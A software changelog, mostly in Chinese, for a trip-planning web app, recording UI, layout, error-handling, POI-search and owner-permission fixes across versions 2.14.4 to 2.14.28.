verify gate: tsc clean / 1029 tests pass.

## [2.14.28] - 2026-04-27

**PR-UU: 共編 chip 改漢堡選單 (共編 / 列印 / 下載 4 formats)（QA round 27）**。

### Added
- **Embedded topbar 漢堡選單** — 替換 PR-RR 的 共編 chip。⋯ icon-btn 36×36 (mockup A `.va-icon-btn` 規格) → portal dropdown 200px 寬：
  - **共編設定** — 走 host `setCollabTripId` 開既有 InfoSheet
  - **列印** — 走 TripPage forwardRef `togglePrint()` 進入 print-mode (既有 hook)
  - **下載 PDF / Markdown / JSON / CSV** — 走 TripPage forwardRef `triggerDownload(format)` (既有 `lib/tripExport.ts` downloadTripFormat)
- 對齊 mockup-trip-selected-v1.html Variant A 完整版（topbar 終於完成 right action group）。

### Changed
- TripPage 改為 `forwardRef<TripPageHandle>` — 暴露 `openSheet` / `triggerDownload` / `togglePrint` 給父層 cross-component 呼叫。
- TripsListPage 加 `tripPageRef = useRef<TripPageHandle>(null)`，傳給 embedded TripPage。

### A11y
- Menu 走 `role="menu"` + items `role="menuitem"`
- Esc / outside click 關閉 + focus return
- Trigger 帶 `aria-haspopup` + `aria-expanded`

verify gate: tsc clean / 1029 tests pass.

## [2.14.27] - 2026-04-27

**PR-TT: hotfix embedded topbar CSS 沒注入 → 子元素 stack vertically（QA round 26）**。

### Fixed
- **Critical layout bug** — `<style>{SCOPED_STYLES}</style>` 原本在 `cardGridMain` JSX 內，embedded mode 不渲染 cardGridMain → CSS 沒注入 → `.tp-embedded-topbar` 用 `<header>` UA 預設 `display: block`，子元素 stack vertically：
  - User 看到 `[← back]` + `[共編 chip]` 兩行而非一行
  - PR-RR 整個 actions slot 視覺被破壞
- 修：`<style>` 提到 component 頂層 `return ()` 的 `<>` 內，永遠注入。
- 桌機 + 手機 同時修復，兩者都正確顯示 `[← back] [trip name] [共編 chip]` 單行 topbar。
- verify gate: tsc clean / 1029 tests pass。

## [2.14.26] - 2026-04-27

**PR-RR: 補齊 mockup A actions slot — 共編 chip 進 embedded topbar（QA round 25）**。

### Changed
- **共編 chip 從 TripPage 搬進 embedded topbar** — 對齊 `mockup-trip-selected-v1.html` Variant A right action group。topbar 變成 `[← back] [trip name] [共編]`。
- TripPage `.tp-trip-actions` chip 在 `noShell` mode 下 hide，避免兩個 共編 entry 重複。
- 共編 chip 點擊呼叫 `setCollabTripId(effectiveSelectedId)` → 開 TripsListPage 既有 InfoSheet（跟卡片 ⋯ → 共編 同 path）。

### TODO
- Variant A 的 ⋯ overflow icon-btn 還沒做（cross-component OverflowMenu wire deferred）。

verify gate: tsc clean / 1029 tests pass.

## [2.14.25] - 2026-04-27

**PR-QQ: embedded topbar 對齊 mockup-trip-v2 canonical（QA round 24）**。

### Changed
- **Embedded topbar 視覺重設** — 對齊 `mockup-trip-v2.html` line 438 `.mobile-topbar` canonical 規格 + `mockup-trip-selected-v1.html` Variant A:
  - Padding 12px → **16px**（mockup standard）
  - Back btn **40×40 transparent** → **36×36 with border + bg-background**（mockup `.icon-btn` pattern）
  - Back icon 20px → 18px
- Title 維持 17px bold 單行（不加 day eyebrow，採 user 偏好的 simple title style）。

### Notes
- Mockup file 寫於 `docs/design-sessions/mockup-trip-selected-v1.html`（3 variants × desktop/mobile demos）做為設計 baseline。
- 共編 chip 與 ⋯ 暫保留在 TripPage 內部；後續可考慮整合進 topbar actions slot。

verify gate: tsc clean / 1029 tests pass.

## [2.14.24] - 2026-04-26

**PR-PP: /trips 架構改 2-pane（去 sheet）+ 5 cards/row + 點選顯示滿版（QA round 23）**。

### Changed (架構)
- **去 sheet** — TripsListPage 不再有右側 sheet pane。AppShell 從 3-pane 改成 2-pane (sidebar 240 + main fluid)。
- **點選 = 滿版 trip** — `/trips?selected=X` 在桌機/手機都把 main 換成滿版 embedded TripPage（含 `[← back] [trip name]` topbar），不再走 sheet。`showEmbeddedTrip` 不分 viewport 同行為。
- **行程 card 一行 5 個** — minmax 200 → 160，加上去 sheet 後 main 變寬：
  - 1024 → 4 cards × 168px
  - 1280 → 5 cards × 179px
  - 1440 → 5 cards × 179px
  - 1920 → 5 cards × 179px (max-width 960 cap)
- 5 cols 在 ≥1280 穩定，符合 user 「一行 5 個」 spec。

### Removed
- `.app-shell:has(> main .tp-trips-shell)[data-layout="3pane"]` sheet width override（已不適用）。
- TripsListPage `sheet` prop 傳給 AppShell。
- Embedded mode 的 `!isDesktop` 限制（現在桌機/手機都走 embedded）。

### Refined
- **Embedded TripPage 吃滿 main 寬** — User 進一步釐清：sidebar 固定後 trip detail 直接吃滿剩餘空間，不要 max-width 限寬。砍掉 `.tp-embedded-content` wrapper（曾短暫加上 max-width 720 後被 user 退回）。

### Tests
- 更新 2 cases：原 `desktop: first trip auto-selected → sheet` 改為新架構 `desktop + no ?selected: card grid only` + `desktop + ?selected: 滿版 embedded`。

verify gate: tsc clean / 123 files / 1029 tests pass.

## [2.14.23] - 2026-04-26

**PR-NN/OO bundle: mobile-topbar 取代 floating back btn + CollabModal → InfoSheet 統一（QA round 22）**。

### Fixed (PR-NN)
- **手機回上一頁自己一行 + 跟 mockup 不符** — 原 `.tp-trips-back-btn` 是 40x40 floating sticky 在 TripPage 之上，獨佔一行。改成 56px 全寬 sticky `.tp-embedded-topbar`（對齊 `mockup-trip-v2.html` line 438 `.mobile-topbar`）：[← back btn] [trip name] 兩欄，glass blur 樣式跟 mockup 一致。
- 修法：刪掉 `.tp-trips-back-btn` CSS + 改 embedded JSX 用 `.tp-embedded-trip` wrapper + `.tp-embedded-topbar` header。

### Changed (PR-OO)
- **桌機共編 ≠ 手機共編** — TripsListPage 卡片 ⋯ → 共編走 `CollabModal`（centered 520px modal），TripPage 共編 chip 走 `InfoSheet`（slide-up sheet）— 兩個 component、兩種視覺。
- 修法：TripsListPage 改用 `InfoSheet` + `CollabSheet`，跟 TripPage 共編 chip 同一 sheet 容器。`CollabModal` 已刪除（unused）。
- 桌機/手機現在都走同樣 slide-up sheet pattern。

verify gate: tsc clean / 1029 tests pass.

## [2.14.22] - 2026-04-26

**PR-LL/MM bundle: sheet 再收緊 + card 比照 mobile 尺寸 RWD（QA round 21）**。

### Fixed (PR-LL)
- **1280 viewport user 仍看到 1 card** — PR-KK 的 sheet 410 + minmax 280 在 1280 inner=587 計算上應該容 2 cols（576），但 macOS scrollbar always-on 模式吃 ~15px 讓 inner=572 < 576 → 掉成 1 col。

### Changed (PR-MM)
- **/map sheet 比照 /trips** — GlobalMapPage 加同樣 sheet override `min(540, 28vw)`，不再走全域 `min(780, 40vw)`。同步解決 1280 viewport map sheet 太大的問題。
- **Sheet 再收緊** — `min(576, 32vw)` → `min(540, 28vw)`：
  - 1280: sheet 358 (28vw)、main 682
  - 1440: sheet 403 (28vw)、main 797
  - 1920: sheet 538 (28vw)、main 1142
  - 2560: sheet 540 (cap)、main 1780
- **Card 比照 mobile 尺寸 + 自動 RWD** — `minmax(280, 1fr)` → `minmax(200, 1fr)`：mobile 2-col 在 375 viewport 每張 ~180，desktop minmax 200 同尺寸基準，auto-fill 隨 viewport 自動加列：
  - 1280 → 3 cards
  - 1440 → 3 cards
  - 1920 → 4 cards
  - 2560 → 4 cards
- 真正的 RWD：viewport 變寬自動增加列數而非卡片變大。

verify gate: tsc clean / 1029 tests pass.

## [2.14.21] - 2026-04-26

**PR-KK: sheet 改 32vw cap 576 — 涵蓋 1280 viewport（QA round 20）**。

### Fixed
- **1280 viewport sheet 仍太大** — PR-JJ 的 `min(576, 40vw)` 在 1280 算 = 512px（沒到 576 cap，被 40vw 鎖死），main 只放 1 card。改 `min(576, 32vw)` 讓 1280 = 410px，main 630 容下 2 cards。
- 1920+ 仍 cap 576 維持 mockup 上限。

| Viewport | sheet | main | cards |
|----------|-------|------|-------|
| 1280 | 410 (32vw) | 630 | 2 |
| 1440 | 461 (32vw) | 739 | 2 |
| 1920 | 576 (cap) | 1104 | 3 |

verify gate: tsc clean / 1029 tests pass.

## [2.14.20] - 2026-04-26

**PR-JJ: /trips sheet cap 鎖在 mockup-1440 的 576px，不讓 wider viewport 長到 780（QA round 19）**。

### Fixed
- **Sheet 在 wider viewport 太大** — PR-II 砍 override 改繼承全域 token `min(780, 40vw)` 在 1440 沒問題（=576），但 user 在 1920+ viewport 會看到 sheet 長到 768，視覺上比例不對。
- 修法：override sheet 改 `min(576px, 40vw)` — 把 mockup-1440 的 576 比例鎖死在**所有 viewport**：
  - 1440 → sheet 576 (40vw)、main 624（mockup canonical）
  - 1920 → sheet **576 (cap)**、main 1104（PR-II 是 768/901，現在 sheet 不再長）
  - 2560 → sheet 576 (cap)、main 1744
- **配套**：shell horizontal padding 24 → 16，讓 1440 main inner=592 ≥ 576，2 cards 確實塞得下（PR-II 的 565 < 576 只能放 1 card 是 bug）。
- 1440 viewport 量到 `240 624 576`、grid 2 cols 各 ~290px。
- verify gate: tsc clean / 1029 tests pass.

## [2.14.19] - 2026-04-26

**PR-II: /trips sheet 比例修回 mockup canonical（QA round 18）**。

### Fixed
- **Sheet 比例不對** — 認真比對 `docs/design-sessions/mockup-trip-v2.html` 線 30 + 167 後修回 canonical：
  - Sheet 寬：`min(440px, 32vw)` → `min(780px, 40vw)`（PR-FF 改窄是錯的）
  - Trip grid：`repeat(3, 1fr)` 強制 → `repeat(auto-fill, minmax(280px, 1fr))` adaptive
- 改動就是把 PR-FF 加的 scoped override 整段砍掉，直接繼承全域 token `--grid-3pane-desktop`（tokens.css 行 95）— DRY 化，跟 trip-detail page sheet 寬度一致。
- 1440 viewport 對齊 mockup：sheet=576px (40vw)、main=624px、2-card auto-fill。
- verify gate: tsc clean / 123 files / 1029 tests pass。

## [2.14.18] - 2026-04-26

**PR-GG/HH bundle: CollabSheet 重新設計 + docs 404 不再噴 5 連 toast（QA round 17）**。

### Fixed (CollabSheet — PR-GG)
- **「移除」按鈕文字直排亂** — row 改單一水平 flex（避免 column 包 email + pill 撐高 row 把 button 擠窄）；按鈕走 terracotta-preview `.btn-destructive` ghost 樣式（transparent + destructive border + nowrap + min-width 64）。
- **「新增」按鈕透明像 disabled** — 走 `.btn-primary` 實心 fill：`var(--color-accent)` bg + `var(--color-accent-foreground)` 文字、hover → `--color-accent-deep`；disabled 只調 opacity 0.55 保留實心橘色，永遠看得出是 primary CTA。
- **role pill 跟 row 沒對齊** — pill 移到 email 同一行 inline，avatar / email / pill / button 四欄 `align-items: center` 對齊；pill 中文化「擁有者 / 共編成員」、放棄 uppercase 英文 role。
- **Owner row 留白對齊** — owner 不渲染 remove button（不可移除），靠 flex 自然收尾。

### Fixed (docs — PR-HH)
- **新行程開出 5 連「找不到這筆資料」error toast** — `useTrip.fetchAllDocs` 對 5 個 docs（flights/checklist/backup/emergency/suggestions）的 404 rejection 各跑一次 `showErrorToast`。docs 是 optional sub-resource（新行程不會自動寫 5 種 docs），404 應靜默略過，不該每個都噴 toast 騷擾使用者。
- 修法：`if (err.code === 'DATA_NOT_FOUND') continue;` 在 toast 觸發前提早 short-circuit。
- 其他 severity（500、網路錯）仍正常 toast — 加 regression-guard 測試確保。

### Tests
- `tests/unit/use-trip-docs-404.test.tsx` 新增 3 cases：5 連 404 不 toast / 500 仍 toast / 部分 200 部分 404 混合。
- verify gate: tsc clean / 123 files / 1029 tests pass。

## [2.14.17] - 2026-04-26

**PR-EE/FF bundle: dark mode 樣式修補 + trips list 卡片均一 + 隱藏 trip-id + sheet 寬度收縮（QA round 15-16）**。

### Fixed (dark mode)
- **⋯ 卡片 kebab button 白圈** — `.tp-card-menu-trigger` 用 `rgba(255,255,255,0.92)` hardcode 白色 → 改 `var(--color-glass-toast)` token (light: cream / dark: cocoa) + `backdrop-filter: blur(8px)`。
- **手機行程詳情返回箭頭白圈** — `.tp-trips-back-btn` 同問題同修法。
- **TW cover dark mode 太亮** — `--color-cover-tw-from: #9E6800`（amber gold）在 dark UI 跳出來太搶眼，改 `#5A4220`（deep amber-brown）。

### Fixed (trips list)
- **隱藏 trip-id** — `cardMeta()` fallback `trip.tripId` 移除 → return `''`。`trip-vduh` 對 user 沒意義，留白勝過顯示亂碼。
- **卡片大小不一** — `.tp-trip-card` 改 `display: flex; flex-direction: column; height: 100%;`，meta `margin-top: auto` 推到底部。grid auto stretch + flex column = 同 row 高度均一。
- **Sheet 寬度過大** — `min(560px, 38vw)` → `min(440px, 32vw)`，對照 mockup-trip-v2 sheet 比例。1440px viewport 主欄變寬 cards 顯示更舒服。

### Internal
- 抓 bug 用 `/browse` 對 prod 套 dark mode 截圖確認。
- User 回報的「奇怪長條圖」 在 headless browse 沒重現 — 可能 Xiaomi 裝置 specific quirk，需實機 debug。
- verify gate: tsc clean / 122 files / 1026 tests pass。

## [2.14.14] - 2026-04-26

**PR-CC: 行程 owner 概念正規化 — 強制 server-side、區分 owner/member badge、不可刪 owner**。User 指示：「行程增加 owner 概念，huiyun 行程 owner = huiyun 帳號、ray 的 = lean.lean@gmail.com，之後誰建立就是誰是 owner，加入共編的是 member。」 + 「設定畫面 members 也要調整 owner 可以加 member 不能刪除自己 owner」。

### Migration (已套用 prod)
- **`migrations/0039_trip_permissions_owner_role.sql`** — 擴充 `trip_permissions.role` CHECK 從 `('admin','member')` 加入 `'owner'`。SQLite 不支援 ALTER TABLE DROP CONSTRAINT，用 swap 表 pattern recreate（含原本 indexes 重建）。
- **Prod data fix（手動執行 wrangler）**：
  - `okinawa-trip-2026-Ray`.owner: `'Ray'` → `'lean.lean@gmail.com'`
  - `okinawa-trip-2026-HuiYun`.owner: `'HuiYun'` → `'penyin@gmail.com'`
  - 對應 trip_permissions 兩 row role: `'member'` → `'owner'`

### Backend
- **POST /api/trips 強制 `owner = auth.email`** — 不再讀 `body.owner`（防偽造）。User 指示「之後的誰建立就是誰是 owner」 — server-side auth 取唯一可信來源。
- **POST /api/trips 自動 INSERT trip_permissions role='owner'** — 取代舊 'admin' 角色。後續 hasPermission 仍認 owner / admin / member 三種。
- **DELETE /api/permissions/:id 阻擋 owner role row** — User 指示「不能刪除自己 owner」。Owner 只能透過未來轉移 endpoint（unimplemented）變更，不可直接 DELETE。回 403 「不可移除行程擁有者」。

### Frontend (CollabSheet)
- **owner badge 用 success 綠色** vs **member badge 用 accent 橘色** — 視覺一眼區分。語意：你是擁有者（強調正向） vs 你是共編成員（次要）。
- **owner row 顯示「擁有者」 label 取代 移除 button** — 視覺強調此 row 不可被移除。Member row 才有 remove button。
- **`Permission.role` type 擴充** `'owner' | 'admin' | 'member'`。

### Internal
- backend 既有 `hasPermission` query 用 `email AND trip_id` 不過濾 role，'owner' / 'admin' / 'member' 都自動 pass — 無需改動。
- Owner transfer 流程（將 owner 從 A 換給 B）尚未實作 — 單向 destructive 需要 confirm + audit + 強制把舊 owner 降成 member。列入 backlog。
- verify gate: tsc clean / functions tsc clean / 122 files / 1026 tests / 53 API files / 525 API tests pass。

## [2.14.13] - 2026-04-26

**PR-Z: CollabSheet 視覺重新設計 — 對照 DESIGN.md + terracotta-preview.html 收齊風格**。User: 版面不一致（移除 button 文字直排、新增 button 看似 disabled、role pill 樣式單薄）。

### Fixed
- **「移除」 button 文字直排** — 加 `white-space: nowrap` + `min-width: 64px` + `flex-shrink: 0`。原本沒 min-width 在容器擠壓時 button 縮到 1 字寬度 → 「移」/「除」 兩字直排亂。
- **「+ 新增」 button 看似 disabled** — disabled 從 `opacity: 0.5` 改 `opacity: 0.55` 但**保留 background fill**，user 仍看得出是 primary CTA 只是 dimmer，不再 transparent 假象。
- **role pill 樣式單薄** — 對照 terracotta-preview `.badge` pattern：rgba(accent, 0.12) bg + accent-deep color + 6px dot prefix + uppercase letter-spacing 0.04em。

### Changed
- **List container 改 single bordered group with dividers**（同 SessionsPage `.tp-list` pattern）— 取代原本 separate row cards。視覺更 compact + 統一感更強。
- **Member row 加 avatar circle**（accent-subtle bg + initial）— 對齊 SessionsPage device-icon pattern。
- **Section head 右側加 count 副標**（`{permissions.length} 人`）— 對照 ConnectedAppsPage `.tp-section-count` pattern。
- **Empty state 改 secondary bg + 更具導引性的文字**（「尚未授權任何成員，可在下方新增。」）。

### Internal
- 移除 inline Tailwind class `flex flex-col gap-2`（list container 改用 dedicated `.tp-collab-list` class）。
- Add input className 從匿名 nested 改 explicit `.tp-collab-add-input`（避免 cascade 不確定性）。
- collab-sheet test fix：`getByText('尚未授權任何成員')` → `getByText(/尚未授權任何成員/)`（regex 容納新加的引導文字）。
- verify gate: tsc clean / 122 files / 1026 tests pass。

## [2.14.12] - 2026-04-26

**PR-BB: NewTripModal 目的地接 POI search autocomplete（強制選擇 / option B）**。User: 「新增行程選的目的地要結合搜尋 poi 藉此知道行程國家與相關 table 資訊」。

### Changed
- **目的地 input 從 free-text 改 POI search autocomplete** — User 必須從搜尋結果選一筆 POI，才能 submit。原本 free-text + `detectCountries()` keyword regex 猜測 country，常常猜錯（沖繩寫成 'Naha' / 巴塞隆納沒列在清單 / 等等都 default JP）→ 現在直接用 Nominatim 真實 ISO alpha-2 country code。
- **`/api/poi-search` 擴充 response** — 加 `country` (uppercase ISO alpha-2) + `country_name` 兩個欄位。Backend 已在 query 時 `addressdetails=1`，只是原本沒回傳；本 PR 把它寫進 PoiSearchResult interface 並 map 進 result rows。Backwards compatible — 既有 caller (InlineAddPoi / ExplorePage) 不讀 country 欄位。

### Added
- **NewTripModal `selectedPoi` state** — debounced search 300ms (低於 InlineAddPoi 的 250ms 因為 modal 場景比較不需即時)，min query length 2 字元。
- **Locked POI chip UI** — 選定後 input 換成 `.tp-new-dest-locked` chip 顯示 POI name + country_name + country code（accent-subtle bg + accent border），可點 ✕ `clearSelectedPoi()` 重新搜尋。
- **Dropdown UI** — `.tp-new-dest-dropdown` absolute 定位於 input 下方，max-height 280px 內捲。每筆結果有 name (callout/700) + address (caption/muted)。

### Removed
- **`detectCountries()` keyword regex** — 不再需要，country 直接從 selected POI 拿。
- **`destination` state** → `destQuery`（input 內容）+ `selectedPoi`（鎖定的 POI）。

### Internal
- `selectedPoi.country` 是 ISO alpha-2 大寫，跟 trips.countries CSV 格式相容（單一 country 直接放，未來支援 multi 可改 CSV）。
- 對 OSM 邊界 POI / 海上 POI 等找不到 country 的特例，submit 時 fallback 'JP'。
- 兩個 submit test 改寫：mock /api/poi-search 回單筆結果 + fireEvent.click 結果 → selectPoi → submit。
- verify gate: tsc clean / functions tsc clean / 122 files / 1026 tests pass / 53 API files / 525 API tests pass。

## [2.14.11] - 2026-04-26

**PR-AA: ⋯ 共編 inline modal + 手機行程詳情返回箭頭（QA round 13 — IA 兩件事）**。

### Changed
- **⋯ 共編點了不再 navigate 到 trip 頁** — User 指示「不要開啟行程頁」。原 PR-Q 走 `navigate('/trips?selected={id}&sheet=collab')` 強制 user 進 trip 詳情。改：TripsListPage 加 `collabTripId` state，TripCardMenu 的 `onCollab` 改 `setCollabTripId(tripId)` 直接觸發 inline modal，trip 列表保留 visible 在背景。

### Added
- **`src/components/trip/CollabModal.tsx`** — 新 modal wrapper，createPortal to body + escape stacking context + z-modal token + Escape key dismiss + backdrop click dismiss。內容是現成 `<CollabSheet />`。Header 含「共編設定」 標題 + ✕ close button。
- **手機行程詳情返回箭頭** — User 指示。`/trips?selected=` mobile embedded mode 在 main 區左上 sticky 顯示 `<button>` with `arrow-left` icon，點了 `setSearchParams(remove 'selected')` 回 list。glass-style 在內容上浮動。Desktop 強 hide（embedded 走 sheet pane 不適用）。

### Internal
- TripsListPage 拿掉 `useNavigate` import（不再 navigate）。
- back button CSS 用 `position: sticky; top: 8px` 跟著 scroll 不消失。
- verify gate: tsc clean / 122 files / 1026 tests pass。

## [2.14.10] - 2026-04-26

**PR-Y: NewTripModal 錯誤訊息真實化 — 修「建立行程失敗，請稍後再試」 generic 掩蓋（QA round 12）**。User: 新增行程失敗（Jessica Yo 截圖）。

### Fixed
- **「建立行程失敗，請稍後再試」 generic toast 掩蓋真實原因** — `handleSubmit` 解 error response 用 `data.message`，但 API (`functions/api/_errors.ts`) 用巢狀 `{ error: { code, message } }` 格式（V2 user-facing standard），所以 `data.message` 永遠 undefined → 永遠 fallback 到 generic 文字。
- **修：改讀 `data.error.message`** — backend `ERROR_MESSAGES` dictionary 已對每個 code 定 friendly 文字（401「請先登入」、403「你沒有此操作的權限」、503「資料庫忙碌中，請稍後再試」等），fix 後 user 看到具體原因可 actionable。

### Internal
- 抓 bug 過程：D1 audit_log 查最近 trip insert events → 沒有 Jessica Yo 對應 row → 證明 POST 沒到 INSERT 步就 fail（驗證 / auth / encoding 之一）→ 對照 NewTripModal handleSubmit 解析邏輯 → 找到 `data.message` 錯位（應 `data.error.message`）。
- 同 pattern bug 可能還在其他 component（用同樣 raw fetch + manual error parse 的）。建議下個 sweep 統一改用 `apiFetch` (`src/lib/apiClient.ts`) 走 `ApiError.fromResponse` — PR-V follow-up scope。
- verify gate: tsc clean / 122 files / 1026 tests pass。

## [2.14.9] - 2026-04-26

**PR-X: ExplorePage 儲存池 toolbar 加刪除 + 跟下方 POI grid 留間隔（QA round 11）**。User: 「儲存的 poi 點選後 加入行程 後面增加刪除 然後點選後顯示的功能列要和景點 poi 要有留間隔」。

### Added
- **「刪除」 button** 加在「加入行程」 後面 — destructive style（透明 bg / destructive border + color，hover bg destructive-bg）。
- **`handleDeleteSelected()`** — confirm dialog → `Promise.all` 對每個 selected id 呼 DELETE `/api/saved-pois/:id` → 部分失敗仍 show 部分成功 toast。
- **`deletingSelected` state + `disabled` 三個 button** during delete in-flight。

### Fixed
- **Toolbar 跟下方 POI grid 沒間隔** — `.explore-toolbar` 加 `margin-bottom: 16px`。原本 toolbar 跟 grid 沒有 gap（兩個都是 `.explore-section` 直接 child，section 沒設 flex/gap），視覺貼在一起。

### Internal
- DELETE endpoint `/api/saved-pois/:id` 已存在（owner / admin only），無需後端改動。
- toolbar-actions flex-wrap 加進去，三個 button 在窄螢幕可換行不擠破。
- verify gate: tsc clean / 122 files / 1026 tests pass。

## [2.14.8] - 2026-04-26

**PR-W: NewTripModal 關閉 X 移到右上角（QA round 10）**。User 截圖紅圈：原本 X 在 form pane 上方，視覺浮在 hero/form 中間區域（mobile）。

### Changed
- **`.tp-new-form-close` 改 `position: absolute; top: 12px; right: 12px;`** — 直接定位 modal box 右上角，覆蓋 hero pane 上層。z-index 2 高過 hero SVG（0/1）。Mobile / desktop 同位置。
- **glass-style** background `rgba(255, 255, 255, 0.92)` + `backdrop-filter: blur(8px)`，在橘色 hero 背景上仍清楚對比。
- **JSX 結構**：`.tp-new-form-top` wrapper 拿掉，close button 直接掛在 `.tp-new-modal` form 之下（form 本身加 `position: relative` 給 absolute child 用）。

### Internal
- 純 CSS + JSX 移位，零邏輯改動。Test ID `new-trip-close` 不變。
- verify gate: tsc clean / 122 files / 1026 tests pass。

## [2.14.7] - 2026-04-26

**PR-V: NewTripModal 真的會捲了 — grid-template-rows + overscroll-behavior（QA round 9）**。User: 「捲動是捲動底部 layer，上方無法用」。Claude 用 /browse 對 prod 測 + 量 DOM 找到根因。

### Fixed
- **Modal 內容看得到但動不了 + scroll 跑到背景 page** — 根因兩層：
  - **Layer 1（form 沒被約束）**：modal `display: grid` 但只設 `grid-template-columns`，沒設 `grid-template-rows`。grid 預設 `grid-auto-rows: auto`，每個 row 取內容高。Form 內容自然撐成 755px，超過 modal 可用空間（max-height 812 - hero 222 = 590px）。Form 自己有 `overflow-y: auto` + `min-height: 0`，但因為「自己沒被父層約束高度」，根本沒進入 overflow 狀態，scroll 不觸發 → user 看到內容被切但動不了。
  - **Layer 2（rubber-band scroll bleed）**：iOS Safari 在 modal 觸 scroll 邊界時會把剩餘動量傳給 ancestor，背景 page (AppShell main 也是 overflow-y: auto) 跟著捲。

### 修法
- **`grid-template-rows: auto 1fr`** — mobile single-column 強制 hero 取自然高度，form 拿剩餘空間（590px）。Form 一被約束，`overflow-y: auto` 真的觸發，內容 755 > clientH 590 = 可捲。
- **`overscroll-behavior: contain`** — form 加上後，scroll 邊界動量被 form 自己吃掉，不會傳到 ancestor。背景 page 不再被誤動。
- **Desktop @media** 加 `grid-template-rows: 1fr` — split-screen 兩欄並排，rows 一個就夠（覆蓋 mobile 的 auto 1fr）。

### 抓 bug 過程（自我測試先做好）
```
1. /browse goto /trips → 登入 onion523 → click 新增行程
2. js measure: modalH=812 ✓, formH=754, formScrollH=755, formClientH=755, canScroll=false
   → form size = its content size (not constrained)
3. js patch: modal.style.gridTemplateRows='auto 1fr'
4. js measure again: formClientH=588, formScrollH=755, canScroll=true ✓
5. 確認映射對 → 寫進 source code
```

### Internal
- 純 CSS 改動 — 1 個 grid-template-rows + 1 個 overscroll-behavior，零 JS 改動。
- 對應 user 上一次截圖 PR-S 修了 z-index，PR-M 修了 max-height，PR-V 終於把 scroll 完整跑通：z-index 高 + portal 出 stacking context + max-height 約束 + grid rows 約束內 child + overscroll 防 bleed = 4 件事缺一不可。
- verify gate: 122 files / 1026 tests pass。

## [2.14.6] - 2026-04-26

**PR-U: 全站錯誤訊息統一 — Toast 跑版修 + 共用 ErrorBanner/InlineError + anti-slop emoji 清（design audit 4 點全修）**。User 指示「全部修」 PR-U/V/W/X bundle。

### Fixed
- **Toast 跑版** — `--spacing-toast-top` 從 `calc(48 + 12) = 60px` 改 `max(16px, env(safe-area-inset-top, 16px))`。原值假設 page 有 sticky topbar (48px)，但 /explore /map /trips landing /sessions 等 mobile page 沒有 topbar，60px 直接覆蓋 page heading。新值對齊 iOS HIG transient notification 慣例 — 頂部 safe area 下方就近顯示，跨 page 一致。

### Added
- **`src/components/shared/ErrorBanner.tsx`** — 統一 page-level / form-level 錯誤訊息 banner。內建 `<Icon name="warning" />` + `role="alert"` + destructive token。Single source of truth 取代全站 12 種重複實作。
- **`src/components/shared/InlineError.tsx`** — 表單欄位下方 / 小範圍 inline 錯誤（紅色 footnote 字 + role=alert）。

### Changed
- **Anti-slop emoji prefix 補完**：
  - `IdeasTabContent.tsx`：`<div>⚠ {error}</div>` → `<Icon name="warning" />` + flex layout
  - `ConsentPage.tsx`：`<div>⚠ {error}</div>` → `<ErrorBanner />` 包
- **9 個 caller 遷移到共用 component**：
  - **ErrorBanner**: `LoginPage` (banner-error) / `SessionsPage` / `ConsentPage` / `TripsListPage` / `ConnectedAppsPage` / `DeveloperAppsPage` / `InlineAddPoi`
  - **InlineError**: `SignupPage` (email + password) / `ResetPasswordPage` (pwError) / `DeveloperAppsPage` (createError) / `NewTripModal` (form error) / `TimelineRail` (saveError)
- **`InlineAddPoi` 移除舊 `.tp-inline-add-error` CSS**（11 行 destructive bg/border style），保留 `.tp-inline-add-error-shell` wrapper margin（2 行）。

### Internal
- 仍保留的舊 class（待 PR-V 收尾遷移）：`.tp-banner-error` 在 SignupPage / ResetPasswordPage / ForgotPasswordPage 是 multi-kind banner（error / warning / info），需要 Banner 元件支援 kind prop 才能完全收斂。`.tp-error-banner` / `.tp-trips-error` / `.tp-consent-error` / `.tp-rail-note-error` / `.tp-new-modal-error` 等舊 CSS 雖已無 caller，留著 dead code 不影響 runtime（下個 sweep 清）。
- backend `_errors.ts` + `src/types/api.ts` 的 `ERROR_MESSAGES` dictionary 已有完整 friendly 文字（`SYS_DB_ERROR: '資料庫忙碌中，請稍後再試'` 等），`ApiError.fromResponse` 自動 parse code → friendly message — apiClient 端不需額外 mapping。
- verify gate: tsc clean / 122 files / 1026 tests pass。

## [2.14.5] - 2026-04-26

**PR-T: ExplorePage 儲存 503 修 — Nominatim raw category 沒映射到 whitelist（QA round 8）**。User 截圖：「搜尋的儲存會出現錯誤」。Claude 自己測 prod 找到根因。

### Fixed
- **ExplorePage 「+ 儲存」 → 503** — `POST /api/pois/find-or-create` 回 503，user toast「目前繁忙碌中，請稍後再試」。根因：ExplorePage 直接送 `type: poi.category || 'poi'`（Nominatim 原始 class，例如 `'tourism'` / `'amenity'` / `'shop'`），不在 `pois.type` CHECK constraint 白名單內（`'hotel','restaurant','shopping','parking','attraction','transport','activity','other'`），SQLite CHECK 失敗 → backend 翻成 SYS_DB_ERROR 503。
- **修：套用 `mapNominatimCategory()`** — InlineAddPoi 一直有這個映射，ExplorePage 沒有。新增共用 `src/lib/poiCategory.ts` 把 mapping 抽出來，ExplorePage + InlineAddPoi 都改 import 用。Nominatim raw → tripline whitelist 已知對應（hotel/lodging/tourism→hotel、restaurant/food/amenity→restaurant、shop/mall/retail→shopping、parking→parking、transport/railway/airport→transport、activity/leisure→activity、其他→attraction）。

### Added
- **`src/lib/poiCategory.ts`** — 新共用 lib，export `mapNominatimCategory(category) → PoiType` + `PoiType` type union。Single source of truth for Nominatim → whitelist mapping。

### Internal
- `InlineAddPoi.tsx` — 移除 inline `mapNominatimCategory` function，改 import from lib。
- `ExplorePage.tsx` — `type: poi.category || 'poi'` → `type: mapNominatimCategory(poi.category)`。
- 抓 bug 用 /browse skill 對 prod 真實登入測試 + 看 network log 抓到「POST /api/pois/find-or-create → 503」 + manual 重 POST with `type: "attraction"` 確認映射後回 200。

## [2.14.4] - 2026-04-26

**PR-S: 補定義 `--z-modal` token，修 NewTripModal 仍被 bottom nav 蓋（QA round 7）**。User 截圖回報 PR-P portal 後 modal 還是會被 nav 切掉、無法捲到底。

### Fixed
- **Modal 仍被 sticky bottom nav 蓋住** — 根因：`--z-modal` token 從沒在 `tokens.css` 定義過，NewTripModal 用 `var(--z-modal, 60)` 全部走 fallback 60，而 `--z-sticky-nav: 200` 比 60 大很多，所以 bottom nav 永遠贏。PR-P 的 `createPortal(document.body)` 雖然 escape 了 stacking context，但 z-index 數字還是輸。
- **修：`tokens.css` 加 `--z-modal: 9000`** — 一行 token 補定義，數字選 9000 是要高過所有 sticky 元素（sticky-nav 200 / fab 300 / quick-panel 350 / info-sheet 401），且留 buffer 給未來更高 priority overlay。NewTripModal 已用 var() 引用，自動生效不需改 component。

### Internal
